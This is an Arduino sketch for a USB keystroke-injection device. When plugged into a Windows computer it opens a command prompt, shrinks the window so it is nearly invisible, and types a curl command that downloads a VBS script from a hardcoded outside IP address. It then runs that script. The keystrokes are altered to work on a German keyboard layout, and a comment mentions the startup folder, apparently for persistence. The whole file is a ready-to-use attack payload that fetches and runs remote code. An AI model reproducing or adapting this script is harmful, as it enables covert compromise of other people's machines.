#include <Keyboard.h>

//Init function
//Include Pin_3 + GROUND Script.disable Button
void setup()
{pinMode(3, INPUT_PULLUP);
if (digitalRead(3) == LOW){
while(1);
}
  // Begining Script
  Keyboard.begin();

  //800 ms to Init
  delay(800);

  //key win+r (open run) wait .6, prt "cmd" & prs ret
  Keyboard.press(KEY_LEFT_GUI);
  Keyboard.press(114);
  Keyboard.releaseAll();
  delay(600);
  Keyboard.print("cmd");
  typeKey(KEY_RETURN);
  delay(800);
  
  //winmgmt_cmd, title & size
  Keyboard.print("title  ");
  typeKey(KEY_RETURN);
  Keyboard.print("mode 16, 1");
  typeKey(KEY_RETURN);
  Keyboard.print("prompt /");
  typeKey(KEY_RETURN);

  //sel dir shell:startup
  Keyboard.print("mkdir tmp");
  delay(80);
  typeKey(KEY_RETURN);
  Keyboard.print("cd tmp");
  delay(80);
  typeKey(KEY_RETURN);
  delay(150);

  //curl http://24.134.148.189/services/arduino/minimizeAll-autostart.vbs --output run.vbs
  Keyboard.print("curl ");
  delay(80);
  Keyboard.print("http>");
  delay(80);
  Keyboard.press(KEY_LEFT_SHIFT);
  delay(80);
  Keyboard.print(77);
  delay(80);
  Keyboard.releaseAll();
  delay(80);
  Keyboard.print("24.134.148.189");
  delay(80);
  Keyboard.press(KEY_LEFT_SHIFT);
  delay(80);
  Keyboard.print("7");
  delay(80);
  Keyboard.releaseAll();
  delay(80);
  Keyboard.print("services");
  delay(80);
  Keyboard.press(KEY_LEFT_SHIFT);
  delay(80);
  Keyboard.print("7");
  delay(80);
  Keyboard.releaseAll();
  delay(80);
  Keyboard.print("arduino");
  delay(80);
  Keyboard.press(KEY_LEFT_SHIFT);
  delay(80);
  Keyboard.print("7");
  delay(80);
  Keyboard.releaseAll();
  delay(80);
  Keyboard.print("minimiyeAll/autostart.vbs //output run.vbs");
  delay(80);
  typeKey(KEY_RETURN);
  delay(250);

  Keyboard.print("run.vbs");
  delay(80);
  typeKey(KEY_RETURN);
  Keyboard.print("exit");
  delay("80");
  typeKey(KEY_RETURN);

  //exit shell
  delay(80);
  Keyboard.print("exit");
  delay(20);
  typeKey(KEY_RETURN);

}

void typeKey(int key)
{
  Keyboard.press(key);
  delay(50);
  Keyboard.release(key);
}

// Unused
void loop() {}
